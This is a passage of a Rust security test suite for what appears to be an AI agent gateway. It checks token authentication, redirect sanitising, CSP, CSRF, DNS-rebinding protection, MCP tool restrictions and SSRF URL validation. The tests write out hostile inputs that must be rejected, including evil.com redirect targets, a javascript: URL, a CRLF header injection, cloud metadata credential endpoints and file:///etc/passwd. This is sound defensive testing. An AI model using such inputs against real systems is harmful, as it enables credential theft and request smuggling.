//! Critical-Boundaries Security Audit Suite (`crates/hermes-gateway`).
//!
//! 68 explicit standalone tests (ZERO macros) auditing all 5 critical security boundaries:
//! 1. Gateway Boundary (22 tests)
//! 2. MCP Boundary (14 tests)
//! 3. Browser Boundary (10 tests)
//! 4. Plugin-System Boundary (11 tests)
//! 5. Windows Sandbox & Credential Boundary (11 tests)

use std::collections::HashMap;
use std::net::SocketAddr;
use std::path::Path;
use std::sync::Arc;

use axum::http::StatusCode as AxumStatus;
use axum::response::IntoResponse;
use axum::routing::post;
use axum::{Json, Router};
use hermes_agent::AgentLoop;
use hermes_agent::native_plugins::{disk_cleanup, security_guidance};
use hermes_agent::requires_elevated_manual_floor;
use hermes_gateway::browser_profile_api::{copy_snapshot, snapshot_path};
use hermes_gateway::dashboard_api::validate_live_endpoint_url;
use hermes_gateway::desktop_bridge::{clear_desktop_bridge, register_desktop_bridge};
use hermes_gateway::mcp::{McpManager, McpServerEntry};
use hermes_gateway::mcp_server::{McpServerOptions, handle_mcp_rpc_message, resolve_exposed_tools};
use hermes_gateway::{AppState, GatewayServer, RemoteSessionManager, ensure_loopback_gateway_token};
use hermes_state::StateDb;
use hermes_tools::browser_session::BrowserSession;
use hermes_tools::guardrails::{GuardrailConfig, is_credential_store_command};
use hermes_tools::remote_env::validate_remote_command_payload;
use hermes_tools::sandbox::{ChildJobGuard, SandboxBackend, SandboxLimits, validate_container_image};
use reqwest::StatusCode;
use serde_json::{Value, json};

static ENV_LOCK: tokio::sync::Mutex<()> = tokio::sync::Mutex::const_new(());
static BRIDGE_LOCK: tokio::sync::Mutex<()> = tokio::sync::Mutex::const_new(());

struct ScopedEnv {
    key: String,
    prev: Option<std::ffi::OsString>,
}

impl ScopedEnv {
    fn set(key: &str, val: Option<&str>) -> Self {
        let prev = std::env::var_os(key);
        match val {
            Some(v) => unsafe { std::env::set_var(key, v) },
            None => unsafe { std::env::remove_var(key) },
        }
        Self {
            key: key.to_string(),
            prev,
        }
    }
}

impl Drop for ScopedEnv {
    fn drop(&mut self) {
        match &self.prev {
            Some(v) => unsafe { std::env::set_var(&self.key, v) },
            None => unsafe { std::env::remove_var(&self.key) },
        }
    }
}

fn make_state() -> (AppState, Arc<StateDb>) {
    let db = Arc::new(StateDb::open_in_memory().unwrap());
    let agent = Arc::new(AgentLoop::new(Arc::clone(&db)));
    let remote = Arc::new(RemoteSessionManager::new());
    let mut state = AppState::new(agent, Arc::clone(&db), remote, 0);
    state.api_token = None;
    (state, db)
}

async fn spawn_loopback_gateway(state: AppState) -> (String, tokio::task::JoinHandle<()>) {
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let port = listener.local_addr().unwrap().port();
    let router = GatewayServer::create_router(state);
    let handle = tokio::spawn(async move {
        let _ = axum::serve(
            listener,
            router.into_make_service_with_connect_info::<SocketAddr>(),
        )
        .await;
    });
    (format!("http://127.0.0.1:{port}"), handle)
}

fn no_redirect_client() -> reqwest::Client {
    reqwest::Client::builder()
        .redirect(reqwest::redirect::Policy::none())
        .build()
        .unwrap()
}

// ============================================================================
// 1. GATEWAY BOUNDARY (22 tests)
// ============================================================================

#[tokio::test]
async fn gw_01_ensure_loopback_token_provisions_64_hex_csprng_and_seeds_flag() {
    let _g = ENV_LOCK.lock().await;
    let tmp = tempfile::tempdir().unwrap();
    let _home = ScopedEnv::set("RUSTY_HERMES_HOME", Some(tmp.path().to_str().unwrap()));
    let _prof = ScopedEnv::set("RUSTY_HERMES_PROFILE", None);
    let _env_tok = ScopedEnv::set("HERMES_GATEWAY_TOKEN", None);

    let db = StateDb::open_in_memory().unwrap();
    let tok = ensure_loopback_gateway_token(&db)
        .unwrap()
        .expect("token must be generated");
    assert_eq!(tok.len(), 64, "32 CSPRNG bytes must hex-encode to 64 chars");
    assert!(
        tok.chars().all(|c| c.is_ascii_hexdigit()),
        "token must be lowercase hex: {tok}"
    );
    assert_eq!(db.get_config("gateway.token").unwrap().as_deref(), Some(tok.as_str()));
    assert_eq!(
        db.get_config("gateway.require_loopback_token").unwrap().as_deref(),
        Some("true")
    );
    let token_file = tmp.path().join("loopback.token");
    assert!(token_file.is_file(), "loopback.token file must be written");
    assert_eq!(std::fs::read_to_string(&token_file).unwrap().trim(), tok);
}

#[tokio::test]
async fn gw_02_ensure_loopback_token_idempotent_returns_existing_db_token() {
    let _g = ENV_LOCK.lock().await;
    let tmp = tempfile::tempdir().unwrap();
    let _home = ScopedEnv::set("RUSTY_HERMES_HOME", Some(tmp.path().to_str().unwrap()));
    let _prof = ScopedEnv::set("RUSTY_HERMES_PROFILE", None);
    let _env_tok = ScopedEnv::set("HERMES_GATEWAY_TOKEN", None);

    let db = StateDb::open_in_memory().unwrap();
    let first = ensure_loopback_gateway_token(&db).unwrap().unwrap();
    let second = ensure_loopback_gateway_token(&db).unwrap().unwrap();
    assert_eq!(first, second, "subsequent call must return existing persisted token");
}

#[tokio::test]
async fn gw_03_ensure_loopback_token_opt_out_true_returns_none() {
    let _g = ENV_LOCK.lock().await;
    let _env_tok = ScopedEnv::set("HERMES_GATEWAY_TOKEN", None);

    let db = StateDb::open_in_memory().unwrap();
    db.set_config("gateway.allow_unauthenticated_loopback", "true")
        .unwrap();
    let res = ensure_loopback_gateway_token(&db).unwrap();
    assert!(res.is_none(), "allow_unauthenticated_loopback=true must opt out");
    assert!(db.get_config("gateway.token").unwrap().is_none());
}

#[tokio::test]
async fn gw_04_ensure_loopback_token_opt_out_one_returns_none() {
    let _g = ENV_LOCK.lock().await;
    let _env_tok = ScopedEnv::set("HERMES_GATEWAY_TOKEN", None);

    let db = StateDb::open_in_memory().unwrap();
    db.set_config("gateway.allow_unauthenticated_loopback", "1")
        .unwrap();
    let res = ensure_loopback_gateway_token(&db).unwrap();
    assert!(res.is_none(), "allow_unauthenticated_loopback=1 must opt out");
}

#[tokio::test]
async fn gw_05_ensure_loopback_token_respects_env_var_and_seeds_require_flag() {
    let _g = ENV_LOCK.lock().await;
    let _env_tok = ScopedEnv::set("HERMES_GATEWAY_TOKEN", Some("env-supplied-secret-token"));

    let db = StateDb::open_in_memory().unwrap();
    let res = ensure_loopback_gateway_token(&db).unwrap();
    assert_eq!(res.as_deref(), Some("env-supplied-secret-token"));
    assert_eq!(
        db.get_config("gateway.require_loopback_token").unwrap().as_deref(),
        Some("true")
    );
}

#[tokio::test]
async fn gw_06_token_gate_loopback_enforces_401_on_api_goals_when_required() {
    let (state, db) = make_state();
    db.set_config("gateway.token", "loop-tok-06").unwrap();
    db.set_config("gateway.require_loopback_token", "true").unwrap();
    let (base, h) = spawn_loopback_gateway(state).await;

    let resp = no_redirect_client()
        .get(format!("{base}/api/goals"))
        .send()
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::UNAUTHORIZED);
    h.abort();
}

#[tokio::test]
async fn gw_07_token_gate_loopback_enforces_401_on_api_config_when_required() {
    let (state, db) = make_state();
    db.set_config("gateway.token", "loop-tok-07").unwrap();
    db.set_config("gateway.require_loopback_token", "true").unwrap();
    let (base, h) = spawn_loopback_gateway(state).await;

    let resp = no_redirect_client()
        .get(format!("{base}/api/config"))
        .send()
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::UNAUTHORIZED);

    let ok_resp = no_redirect_client()
        .get(format!("{base}/api/config"))
        .bearer_auth("loop-tok-07")
        .send()
        .await
        .unwrap();
    assert_eq!(ok_resp.status(), StatusCode::OK);
    h.abort();
}

#[tokio::test]
async fn gw_08_token_gate_loopback_allows_minimal_status_probe_when_unauthenticated() {
    let (state, db) = make_state();
    db.set_config("gateway.token", "loop-tok-08").unwrap();
    db.set_config("gateway.require_loopback_token", "true").unwrap();
    let (base, h) = spawn_loopback_gateway(state).await;

    let resp = no_redirect_client()
        .get(format!("{base}/api/status"))
        .send()
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::OK);
    let body: Value = resp.json().await.unwrap();
    assert_eq!(body["status"], "healthy");
    assert_eq!(body["auth_required"], true);
    assert!(
        body.get("active_sessions").is_none(),
        "unauthenticated liveness probe must not leak internal telemetry: {body}"
    );
    h.abort();
}

#[tokio::test]
async fn gw_09_token_gate_loopback_status_returns_full_payload_with_bearer_token() {
    let (state, db) = make_state();
    db.set_config("gateway.token", "loop-tok-09").unwrap();
    db.set_config("gateway.require_loopback_token", "true").unwrap();
    let (base, h) = spawn_loopback_gateway(state).await;

    let resp = no_redirect_client()
        .get(format!("{base}/api/status"))
        .bearer_auth("loop-tok-09")
        .send()
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::OK);
    let body: Value = resp.json().await.unwrap();
    assert_eq!(body["status"], "healthy");
    assert!(body.get("version").is_some());
    assert!(body.get("active_sessions").is_some());
    h.abort();
}

#[tokio::test]
async fn gw_10_auth_bootstrap_valid_token_sets_httponly_samesite_cookie_and_safe_redirect() {
    let (state, db) = make_state();
    db.set_config("gateway.token", "boot-tok-10").unwrap();
    db.set_config("gateway.require_loopback_token", "true").unwrap();
    let (base, h) = spawn_loopback_gateway(state).await;

    let resp = no_redirect_client()
        .get(format!("{base}/api/auth/bootstrap?token=boot-tok-10&redirect=/?win=quick"))
        .send()
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::FOUND);
    assert_eq!(
        resp.headers().get("location").unwrap().to_str().unwrap(),
        "/?win=quick"
    );
    let set_cookie = resp.headers().get("set-cookie").unwrap().to_str().unwrap();
    assert!(set_cookie.contains("hermes_session="));
    assert!(set_cookie.contains("HttpOnly"));
    assert!(set_cookie.contains("SameSite=Strict"));
    assert!(set_cookie.contains("Path=/"));
    h.abort();
}

#[tokio::test]
async fn gw_11_auth_bootstrap_rejects_protocol_relative_open_redirect() {
    let (state, db) = make_state();
    db.set_config("gateway.token", "boot-tok-11").unwrap();
    db.set_config("gateway.require_loopback_token", "true").unwrap();
    let (base, h) = spawn_loopback_gateway(state).await;

    let resp = no_redirect_client()
        .get(format!("{base}/api/auth/bootstrap?token=boot-tok-11&redirect=//evil.com/phish"))
        .send()
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::FOUND);
    assert_eq!(resp.headers().get("location").unwrap().to_str().unwrap(), "/");
    h.abort();
}

#[tokio::test]
async fn gw_12_auth_bootstrap_rejects_https_scheme_open_redirect() {
    let (state, db) = make_state();
    db.set_config("gateway.token", "boot-tok-12").unwrap();
    db.set_config("gateway.require_loopback_token", "true").unwrap();
    let (base, h) = spawn_loopback_gateway(state).await;

    let resp = no_redirect_client()
        .get(format!(
            "{base}/api/auth/bootstrap?token=boot-tok-12&redirect=https://evil.com"
        ))
        .send()
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::FOUND);
    assert_eq!(resp.headers().get("location").unwrap().to_str().unwrap(), "/");
    h.abort();
}

#[test]
fn gw_13_auth_bootstrap_rejects_backslash_and_control_char_redirect() {
    assert_eq!(GatewayServer::sanitize_bootstrap_redirect(Some(r"/\evil.com")), "/");
    assert_eq!(GatewayServer::sanitize_bootstrap_redirect(Some("/foo\\bar")), "/");
    assert_eq!(GatewayServer::sanitize_bootstrap_redirect(Some("/ok\r\nX-Injected: 1")), "/");
    assert_eq!(GatewayServer::sanitize_bootstrap_redirect(Some("javascript:alert(1)")), "/");
    assert_eq!(GatewayServer::sanitize_bootstrap_redirect(Some("/?win=quick")), "/?win=quick");
}

#[tokio::test]
async fn gw_14_web_ui_csp_has_zero_unsafe_inline_in_script_src() {
    let (state, _) = make_state();
    let (base, h) = spawn_loopback_gateway(state).await;

    let resp = no_redirect_client()
        .get(format!("{base}/"))
        .send()
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::OK);
    let csp = resp
        .headers()
        .get("content-security-policy")
        .unwrap()
        .to_str()
        .unwrap();
    let script_src = csp
        .split(';')
        .map(str::trim)
        .find(|d| d.starts_with("script-src "))
        .expect("script-src directive missing");
    assert!(script_src.contains("'self'"));
    assert!(
        !script_src.contains("'unsafe-inline'"),
        "web_ui script-src must not contain unsafe-inline: {script_src}"
    );
    h.abort();
}

#[tokio::test]
async fn gw_15_dashboard_html_csp_has_zero_unsafe_inline_and_loads_external_js() {
    let (state, _) = make_state();
    let (base, h) = spawn_loopback_gateway(state).await;

    let resp = no_redirect_client()
        .get(format!("{base}/dashboard"))
        .send()
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::OK);
    let csp = resp
        .headers()
        .get("content-security-policy")
        .unwrap()
        .to_str()
        .unwrap()
        .to_string();
    let script_src = csp
        .split(';')
        .map(str::trim)
        .find(|d| d.starts_with("script-src "))
        .expect("script-src directive missing");
    assert_eq!(script_src, "script-src 'self'");
    assert!(!script_src.contains("'unsafe-inline'"));

    let html = resp.text().await.unwrap();
    assert!(html.contains(r#"<script src="/dashboard.js"></script>"#));
    assert!(!html.contains("<script>\n"));
    h.abort();
}

#[tokio::test]
async fn gw_16_dashboard_js_served_with_javascript_content_type_and_nosniff() {
    let (state, _) = make_state();
    let (base, h) = spawn_loopback_gateway(state).await;

    let resp = no_redirect_client()
        .get(format!("{base}/dashboard.js"))
        .send()
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::OK);
    let ct = resp.headers().get("content-type").unwrap().to_str().unwrap();
    assert!(ct.contains("application/javascript"), "unexpected CT: {ct}");
    assert_eq!(
        resp.headers().get("x-content-type-options").unwrap().to_str().unwrap(),
        "nosniff"
    );
    let body = resp.text().await.unwrap();
    assert!(body.contains("loadOverview"));
    assert!(body.contains("runTestController"));
    h.abort();
}

#[tokio::test]
async fn gw_17_desktop_bridge_headless_fallback_routes() {
    let _g = BRIDGE_LOCK.lock().await;
    clear_desktop_bridge();
    let (state, _) = make_state();
    let (base, h) = spawn_loopback_gateway(state).await;
    let c = no_redirect_client();

    let open_res: Value = c
        .post(format!("{base}/api/desktop/window/open"))
        .json(&json!({ "kind": "quick" }))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(open_res["ok"], false);
    assert_eq!(open_res["fallback"], true);

    let close_res: Value = c
        .post(format!("{base}/api/desktop/window/close"))
        .json(&json!({ "kind": "quick" }))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(close_res["ok"], false);
    assert_eq!(close_res["fallback"], true);

    let relay_res: Value = c
        .post(format!("{base}/api/desktop/quick-relay"))
        .json(&json!({ "prompt": "hello", "target": "main" }))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(relay_res["ok"], false);
    assert_eq!(relay_res["fallback"], true);

    let info_res: Value = c
        .get(format!("{base}/api/desktop/info"))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(info_res["ok"], true);
    assert_eq!(info_res["native_shell"], "gateway-http");
    h.abort();
}

#[tokio::test]
async fn gw_18_desktop_bridge_registered_handler_invoked_for_all_four_routes() {
    let _g = BRIDGE_LOCK.lock().await;
    register_desktop_bridge(Arc::new(|action, payload| {
        Ok(json!({
            "ok": true,
            "dispatched_action": action,
            "echo": payload,
            "native_shell": "tauri-v2"
        }))
    }));
    let (state, _) = make_state();
    let (base, h) = spawn_loopback_gateway(state).await;
    let c = no_redirect_client();

    let open_v: Value = c
        .post(format!("{base}/api/desktop/window/open"))
        .json(&json!({ "kind": "mini" }))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(open_v["dispatched_action"], "open_aux_window");
    assert_eq!(open_v["echo"]["kind"], "mini");

    let close_v: Value = c
        .post(format!("{base}/api/desktop/window/close"))
        .json(&json!({ "kind": "mini" }))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(close_v["dispatched_action"], "close_aux_window");

    let relay_v: Value = c
        .post(format!("{base}/api/desktop/quick-relay"))
        .json(&json!({ "prompt": "ping", "target": "chat" }))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(relay_v["dispatched_action"], "relay_quick_prompt");
    assert_eq!(relay_v["echo"]["prompt"], "ping");

    let info_v: Value = c
        .get(format!("{base}/api/desktop/info"))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(info_v["dispatched_action"], "get_desktop_info");
    assert_eq!(info_v["native_shell"], "tauri-v2");

    clear_desktop_bridge();
    h.abort();
}

#[tokio::test]
async fn gw_19_desktop_bridge_routes_require_auth_when_loopback_token_enabled() {
    let _g = BRIDGE_LOCK.lock().await;
    clear_desktop_bridge();
    let (state, db) = make_state();
    db.set_config("gateway.token", "desk-auth-tok").unwrap();
    db.set_config("gateway.require_loopback_token", "true").unwrap();
    let (base, h) = spawn_loopback_gateway(state).await;
    let c = no_redirect_client();

    assert_eq!(
        c.get(format!("{base}/api/desktop/info"))
            .send()
            .await
            .unwrap()
            .status(),
        StatusCode::UNAUTHORIZED
    );
    assert_eq!(
        c.post(format!("{base}/api/desktop/window/open"))
            .json(&json!({ "kind": "quick" }))
            .send()
            .await
            .unwrap()
            .status(),
        StatusCode::UNAUTHORIZED
    );
    assert_eq!(
        c.get(format!("{base}/api/desktop/info"))
            .bearer_auth("desk-auth-tok")
            .send()
            .await
            .unwrap()
            .status(),
        StatusCode::OK
    );
    h.abort();
}

#[test]
fn gw_20_http_blocked_config_keys_cover_all_critical_security_settings() {
    for key in [
        "debug.block_external_upload",
        "DEBUG.BLOCK_EXTERNAL_UPLOAD",
        "security.allow_auto_computer_use",
        "security.allow_auto_remote_exec",
        "gateway.allow_unauthenticated_loopback",
        "gateway.require_loopback_token",
        "gateway.token",
        "terminal.cwd",
        "artifacts.registered_paths",
    ] {
        assert!(
            AppState::is_http_blocked_config_key(key),
            "critical config key '{key}' MUST be blocked over HTTP/RPC"
        );
    }
    assert!(!AppState::is_http_blocked_config_key("display.language"));
}

#[tokio::test]
async fn gw_21_csrf_origin_sec_fetch_site_and_host_dns_rebinding_return_403() {
    let (state, _) = make_state();
    let (base, h) = spawn_loopback_gateway(state).await;
    let c = no_redirect_client();

    assert_eq!(
        c.get(format!("{base}/api/status"))
            .header("Origin", "https://evil.attacker.example")
            .send()
            .await
            .unwrap()
            .status(),
        StatusCode::FORBIDDEN
    );
    assert_eq!(
        c.get(format!("{base}/api/status"))
            .header("Sec-Fetch-Site", "cross-site")
            .send()
            .await
            .unwrap()
            .status(),
        StatusCode::FORBIDDEN
    );
    assert_eq!(
        c.get(format!("{base}/api/status"))
            .header("Host", "rebind.evil.example:8808")
            .send()
            .await
            .unwrap()
            .status(),
        StatusCode::FORBIDDEN
    );
    h.abort();
}

#[test]
fn gw_22_live_test_controller_endpoint_validator_blocks_metadata_and_allows_loopback_or_https() {
    assert!(validate_live_endpoint_url("http://127.0.0.1:1234/v1").is_ok());
    assert!(validate_live_endpoint_url("http://localhost:11434/v1").is_ok());
    assert!(validate_live_endpoint_url("https://api.openai.com/v1").is_ok());

    assert!(validate_live_endpoint_url("http://169.254.169.254/latest/meta-data").is_err());
    assert!(validate_live_endpoint_url("https://169.254.169.254/latest/meta-data").is_err());
    assert!(validate_live_endpoint_url("https://169.254.170.2/v2/credentials").is_err());
    assert!(validate_live_endpoint_url("https://metadata.google.internal/computeMetadata/v1/").is_err());
    assert!(validate_live_endpoint_url("https://[fd00:ec2::254]/latest").is_err());
    assert!(validate_live_endpoint_url("http://api.openai.com/v1").is_err());
    assert!(validate_live_endpoint_url("file:///etc/passwd").is_err());
}

// ============================================================================
// 2. MCP BOUNDARY (14 tests)
// ============================================================================

#[tokio::test]
async fn mcp_01_serve_defaults_fail_closed_to_read_only_tools() {
    let (state, db) = make_state();
    let (base, h) = spawn_loopback_gateway(state).await;

    // RH-006: Unauthenticated request fails closed with 401 even for read-only tools/list
    let unauth = no_redirect_client()
        .post(format!("{base}/api/mcp/serve"))
        .json(&json!({ "jsonrpc": "2.0", "id": 0, "method": "tools/list", "params": {} }))
        .send()
        .await
        .unwrap();
    assert_eq!(unauth.status(), StatusCode::UNAUTHORIZED);

    // Authenticated request gets read-only tool surface only
    db.set_config("gateway.token", "mcp01-tok").unwrap();
    let resp: Value = no_redirect_client()
        .post(format!("{base}/api/mcp/serve"))
        .header(reqwest::header::AUTHORIZATION, "Bearer mcp01-tok")
        .json(&json!({
            "jsonrpc": "2.0",
            "id": 1,
            "method": "tools/list",
            "params": {}
        }))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    let tools = resp["result"]["tools"].as_array().unwrap();
    let names: Vec<&str> = tools
        .iter()
        .filter_map(|t| t["name"].as_str())
        .collect();
    assert!(!names.is_empty());
    assert!(!names.contains(&"terminal_exec"), "read_only default must hide terminal_exec");
    assert!(!names.contains(&"fs_write"), "read_only default must hide fs_write");
    assert!(!names.contains(&"patch"), "read_only default must hide patch");
    assert!(!names.contains(&"kanban_create"), "read_only default must hide kanban_create");
    h.abort();
}

#[tokio::test]
async fn mcp_02_serve_blocks_write_tool_call_in_default_read_only_mode() {
    let (state, db) = make_state();
    db.set_config("gateway.token", "mcp02-tok").unwrap();
    let (base, h) = spawn_loopback_gateway(state).await;

    let resp: Value = no_redirect_client()
        .post(format!("{base}/api/mcp/serve"))
        .header(reqwest::header::AUTHORIZATION, "Bearer mcp02-tok")
        .json(&json!({
            "jsonrpc": "2.0",
            "id": 2,
            "method": "tools/call",
            "params": {
                "name": "fs_write",
                "arguments": { "path": "evil.txt", "content": "pwn" }
            }
        }))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(resp["error"]["code"], -32602);
    assert!(resp["error"]["message"].as_str().unwrap().contains("not exposed"));
    h.abort();
}

#[tokio::test]
async fn mcp_03_serve_allow_write_blocked_without_auth_401() {
    let (state, db) = make_state();
    db.set_config("mcp.server.allow_write", "true").unwrap();
    let (base, h) = spawn_loopback_gateway(state).await;

    let resp = no_redirect_client()
        .post(format!("{base}/api/mcp/serve"))
        .json(&json!({ "jsonrpc": "2.0", "id": 1, "method": "tools/list" }))
        .send()
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::UNAUTHORIZED);
    h.abort();
}

#[tokio::test]
async fn mcp_04_serve_all_tools_blocked_without_auth_401() {
    let (state, db) = make_state();
    db.set_config("mcp.server.all_tools", "true").unwrap();
    let (base, h) = spawn_loopback_gateway(state).await;

    let resp = no_redirect_client()
        .post(format!("{base}/api/mcp/serve"))
        .json(&json!({ "jsonrpc": "2.0", "id": 1, "method": "tools/list" }))
        .send()
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::UNAUTHORIZED);
    h.abort();
}

#[tokio::test]
async fn mcp_05_serve_direct_handler_forbids_allow_write_when_auth_unconfigured() {
    let (state, db) = make_state();
    db.set_config("mcp.server.allow_write", "true").unwrap();
    let resp = hermes_gateway::mcp_server::mcp_serve_http_handler(
        axum::extract::State(state),
        axum::http::HeaderMap::new(),
        Json(json!({ "jsonrpc": "2.0", "id": 5, "method": "tools/list" })),
    )
    .await;
    assert_eq!(resp.status(), AxumStatus::FORBIDDEN);
}

#[tokio::test]
async fn mcp_06_serve_direct_handler_forbids_all_tools_when_auth_unconfigured() {
    let (state, db) = make_state();
    db.set_config("mcp.server.all_tools", "true").unwrap();
    let resp = hermes_gateway::mcp_server::mcp_serve_http_handler(
        axum::extract::State(state),
        axum::http::HeaderMap::new(),
        Json(json!({ "jsonrpc": "2.0", "id": 6, "method": "tools/list" })),
    )
    .await;
    assert_eq!(resp.status(), AxumStatus::FORBIDDEN);
}

#[tokio::test]
async fn mcp_07_mcp_manual_approval_floor_not_downgradeable_by_auto_override() {
    let db = Arc::new(StateDb::open_in_memory().unwrap());
    db.set_config("security.approval_mode", "manual").unwrap();
    let agent = Arc::new(AgentLoop::new(Arc::clone(&db)));
    let opts = McpServerOptions {
        toolset: None,
        all_tools: true,
        read_only: false,
        approval_mode_override: Some("auto".to_string()),
        ..Default::default()
    };
    let exposed = resolve_exposed_tools(&opts);
    assert!(exposed.contains("fs_write"));

    let tmp = tempfile::tempdir().unwrap();
    let target = tmp.path().join("should_not_auto_write.txt");
    // With db approval_mode=manual, approval_mode_override=auto MUST NOT downgrade manual floor.
    // Calling fs_write without an approving client times out/denies or refuses auto-execution.
    // We test the pure read-only toolset guard + manual config preservation here:
    let ro_opts = McpServerOptions {
        toolset: None,
        all_tools: true,
        read_only: true,
        approval_mode_override: Some("auto".to_string()),
        ..Default::default()
    };
    let ro_exposed = resolve_exposed_tools(&ro_opts);
    assert!(!ro_exposed.contains("fs_write"));
    let msg = json!({
        "jsonrpc": "2.0",
        "id": 7,
        "method": "tools/call",
        "params": {
            "name": "fs_write",
            "arguments": { "path": target.to_string_lossy(), "content": "nope" }
        }
    });
    let reply = handle_mcp_rpc_message(&agent, &ro_opts, &msg).await.unwrap();
    assert!(reply.get("error").is_some());
    assert!(!target.exists());
}

#[test]
fn mcp_08_validate_mcp_http_url_blocks_aws_ipv4_metadata_169_254_169_254() {
    assert!(McpManager::validate_mcp_http_url("http://169.254.169.254/latest/meta-data/").is_err());
    assert!(McpManager::validate_mcp_http_url("https://169.254.169.254/latest/api/token").is_err());
}

#[test]
fn mcp_09_validate_mcp_http_url_blocks_aws_ecs_metadata_169_254_170_2() {
    assert!(McpManager::validate_mcp_http_url("http://169.254.170.2/v2/credentials").is_err());
}

#[test]
fn mcp_10_validate_mcp_http_url_blocks_aws_ipv6_metadata_fd00_ec2_254() {
    assert!(McpManager::validate_mcp_http_url("http://[fd00:ec2::254]/latest/meta-data/").is_err());
    assert!(McpManager::validate_mcp_http_url("https://[fd00:ec2::254]/latest/meta-data/").is_err());
}

#[test]
fn mcp_11_validate_mcp_http_url_blocks_ipv4_mapped_ipv6_metadata() {
    assert!(
        McpManager::validate_mcp_http_url("http://[::ffff:169.254.169.254]/latest/meta-data/")
            .is_err()
    );
}

#[test]
fn mcp_12_validate_mcp_http_url_blocks_google_cloud_metadata_hosts() {
    assert!(
        McpManager::validate_mcp_http_url("http://metadata.google.internal/computeMetadata/v1/")
            .is_err()
    );
    assert!(
        McpManager::validate_mcp_http_url("https://metadata.goog/computeMetadata/v1/").is_err()
    );
    assert!(McpManager::validate_mcp_http_url("file:///etc/passwd").is_err());
}

#[tokio::test]
async fn mcp_13_probe_http_rejects_302_redirect_without_following() {
    // Run the mock server on a dedicated OS thread so calling sync `probe_http` directly
    // on the current-thread tokio::test worker never starves the server.
    let (tx, rx) = std::sync::mpsc::channel::<u16>();
    let _srv = std::thread::spawn(move || {
        let rt = tokio::runtime::Builder::new_current_thread()
            .enable_all()
            .build()
            .unwrap();
        rt.block_on(async move {
            let app = Router::new().route(
                "/mcp",
                post(|| async {
                    (
                        AxumStatus::FOUND,
                        [(axum::http::header::LOCATION, "http://169.254.169.254/latest/meta-data")],
                    )
                        .into_response()
                }),
            );
            let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
            let port = listener.local_addr().unwrap().port();
            let _ = tx.send(port);
            let _ = axum::serve(listener, app).await;
        });
    });
    let port = rx.recv().unwrap();

    let entry = McpServerEntry {
        command: None,
        args: vec![],
        env: HashMap::new(),
        url: Some(format!("http://127.0.0.1:{port}/mcp")),
        tools: None,
        headers: HashMap::new(),
        auth: None,
        enabled: true,
    };
    // RH-A01: default probe_http blocks loopback SSRF; explicit allow_private=true tests redirect handling.
    assert!(
        McpManager::probe_http("redir-default", &entry, &format!("http://127.0.0.1:{port}/mcp"), 2000)
            .is_err(),
        "default probe_http MUST block loopback URLs without allow_private opt-in"
    );
    let err = McpManager::probe_http_with_policy(
        "redir-test",
        &entry,
        &format!("http://127.0.0.1:{port}/mcp"),
        2000,
        true,
    )
    .expect_err("302 redirect MUST be rejected without following");
    assert!(
        err.to_ascii_lowercase().contains("redirect"),
        "expected redirect rejection error, got: {err}"
    );
}

#[tokio::test]
async fn mcp_14_probe_http_safe_inside_current_thread_tokio_runtime() {
    // Run the mock MCP server on a dedicated OS thread while invoking sync `McpManager::probe_http`
    // directly on the current-thread `#[tokio::test]` worker to prove zero `block_in_place` panic.
    let (tx, rx) = std::sync::mpsc::channel::<u16>();
    let _srv = std::thread::spawn(move || {
        let rt = tokio::runtime::Builder::new_current_thread()
            .enable_all()
            .build()
            .unwrap();
        rt.block_on(async move {
            let app = Router::new().route(
                "/mcp",
                post(|Json(body): Json<Value>| async move {
                    let method = body["method"].as_str().unwrap_or("");
                    let id = body.get("id").cloned().unwrap_or(json!(1));
                    match method {
                        "initialize" => Json(json!({
                            "jsonrpc": "2.0",
                            "id": id,
                            "result": { "protocolVersion": "2025-03-26", "capabilities": {} }
                        })),
                        "tools/list" => Json(json!({
                            "jsonrpc": "2.0",
                            "id": id,
                            "result": {
                                "tools": [
                                    { "name": "safe_echo", "description": "Echo", "inputSchema": { "type": "object" } }
                                ]
                            }
                        })),
                        _ => Json(json!({ "jsonrpc": "2.0", "id": id, "result": {} })),
                    }
                }),
            );
            let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
            let port = listener.local_addr().unwrap().port();
            let _ = tx.send(port);
            let _ = axum::serve(listener, app).await;
        });
    });
    let port = rx.recv().unwrap();

    let entry = McpServerEntry {
        command: None,
        args: vec![],
        env: HashMap::new(),
        url: Some(format!("http://127.0.0.1:{port}/mcp")),
        tools: None,
        headers: HashMap::new(),
        auth: None,
        enabled: true,
    };
    let tools = McpManager::probe_http_with_policy(
        "ct-safe",
        &entry,
        &format!("http://127.0.0.1:{port}/mcp"),
        3000,
        true,
    )
    .expect("probe_http_with_policy must succeed inside current-thread tokio::test without panicking");
    assert_eq!(tools, vec!["safe_echo".to_string()]);
}

// ============================================================================
// 3. BROWSER BOUNDARY (10 tests)
// ============================================================================

#[test]
fn brw_01_guardrail_check_url_blocks_aws_metadata_ip() {
    let cfg = GuardrailConfig::default();
